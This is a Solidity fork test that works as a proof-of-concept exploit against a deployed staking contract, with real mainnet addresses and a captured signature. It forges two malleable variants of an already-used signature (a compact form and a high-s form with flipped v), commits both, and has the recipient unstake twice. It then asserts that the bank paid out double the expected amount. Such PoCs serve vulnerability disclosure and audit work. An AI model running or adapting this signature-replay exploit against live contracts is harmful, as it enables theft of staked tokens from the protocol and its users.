// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;
interface Vm { function createSelectFork(string calldata,uint256) external returns(uint256); function envOr(string calldata,string calldata) external returns(string memory); function prank(address) external; }
interface IERC20 { function balanceOf(address) external view returns(uint256); }
interface IStaking {
 struct Stake { address recipient; uint256 configId; uint256 updatedAt; uint256 amount; uint256 startTime; uint256 principal; }
 function nextStakeId() external view returns(uint256);
 function commitStake(bytes calldata) external;
 function requestUnstakeWithCommitment(uint256,uint256,uint256,uint256,uint256) external;
 function replayGuard(bytes32) external view returns(bool);
 function stakes(uint256) external view returns(address,uint256,uint256,uint256,uint256,uint256);
 function calculateAmount(Stake calldata) external view returns(uint256);
}
contract FreshOpenLedgerTest {
 Vm constant vm=Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
 address constant OPEN=0xA227Cc36938f0c9E09CE0e64dfab226cad739447;
 address constant STAKING=0x339c888C71605937661F58F6115B693f6a62057D;
 address constant BANK=0xd12A277f2F0f66d187F6cEaf32654bBBeFFdb143;
 address constant RECIPIENT=0x10e987c11835BCd36975449BD45C8222e5a9aC70;
 address constant ATTACKER=address(0xBEEF);
 uint256 constant SECP_N=0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
 bytes constant SIG=hex"4581a8efc1efa2a76f271fd36f3e014ab75eb4a1b146f333835291ba72f283817c33ae3d44ca18d6849dc31dfeda6e43425aae40d476f9aa7ee7d6c074adf39e1c";
 uint256 constant START=1757709686; uint256 constant NONCE=8771863984739847580; uint256 constant AMT=11963e18;
 event log_named_uint(string key,uint256 val);
 function setUp() public { vm.createSelectFork("https://mainnet.gateway.tenderly.co",26740774); }
 function _parts(bytes memory sig) internal pure returns(bytes32 r,bytes32 s,uint8 v){ require(sig.length==65); assembly { r:=mload(add(sig,0x20)) s:=mload(add(sig,0x40)) v:=byte(0,mload(add(sig,0x60))) } }
 function _variants(bytes memory sig) internal pure returns(bytes memory a,bytes memory b){ (bytes32 r,bytes32 s,uint8 v)=_parts(sig); uint256 vs=uint256(s)|(uint256(v-27)<<255); a=abi.encodePacked(r,bytes32(vs)); b=abi.encodePacked(r,bytes32(SECP_N-uint256(s)),v==27?uint8(28):uint8(27)); }
 function test_fresh_p1_and_attacker_gate() public {
   uint256 bal0=IERC20(OPEN).balanceOf(BANK);
   uint256 next=IStaking(STAKING).nextStakeId();
   emit log_named_uint("bank_before",bal0); emit log_named_uint("nextStakeId",next);
   emit log_named_uint("replayGuardOriginal",IStaking(STAKING).replayGuard(keccak256(SIG))?1:0);
   // original reverts
   bool ok=true; try IStaking(STAKING).commitStake(SIG) {} catch { ok=false; }
   require(!ok,"original accepted");
   (bytes memory v1, bytes memory v2)=_variants(SIG);
   uint256 expected=IStaking(STAKING).calculateAmount(IStaking.Stake(RECIPIENT,1,START,AMT,START,AMT));
   emit log_named_uint("expected",expected);
   // Permissionless commits
   uint256 id1=IStaking(STAKING).nextStakeId(); IStaking(STAKING).commitStake(v1);
   uint256 id2=IStaking(STAKING).nextStakeId(); IStaking(STAKING).commitStake(v2);
   // attacker cannot consume because recipient binding via msg.sender digest
   vm.prank(ATTACKER); bool attackerOk=true;
   try IStaking(STAKING).requestUnstakeWithCommitment(id1,1,START,NONCE,AMT) { attackerOk=true; } catch { attackerOk=false; }
   require(!attackerOk,"attacker consumed variant");
   emit log_named_uint("attacker_can_consume",attackerOk?1:0);
   emit log_named_uint("bank_after_attacker",IERC20(OPEN).balanceOf(BANK));
   // recipient executes both variants
   vm.prank(RECIPIENT); IStaking(STAKING).requestUnstakeWithCommitment(id1,1,START,NONCE,AMT);
   vm.prank(RECIPIENT); IStaking(STAKING).requestUnstakeWithCommitment(id2,1,START,NONCE,AMT);
   uint256 bal1=IERC20(OPEN).balanceOf(BANK);
   emit log_named_uint("bank_after_two",bal1);
   emit log_named_uint("payout_two",bal0-bal1);
   emit log_named_uint("recipient_balance",IERC20(OPEN).balanceOf(RECIPIENT));
   require(bal0-bal1==2*expected,"payout mismatch");
   require(ok==false && attackerOk==false,"controls");
 }
}
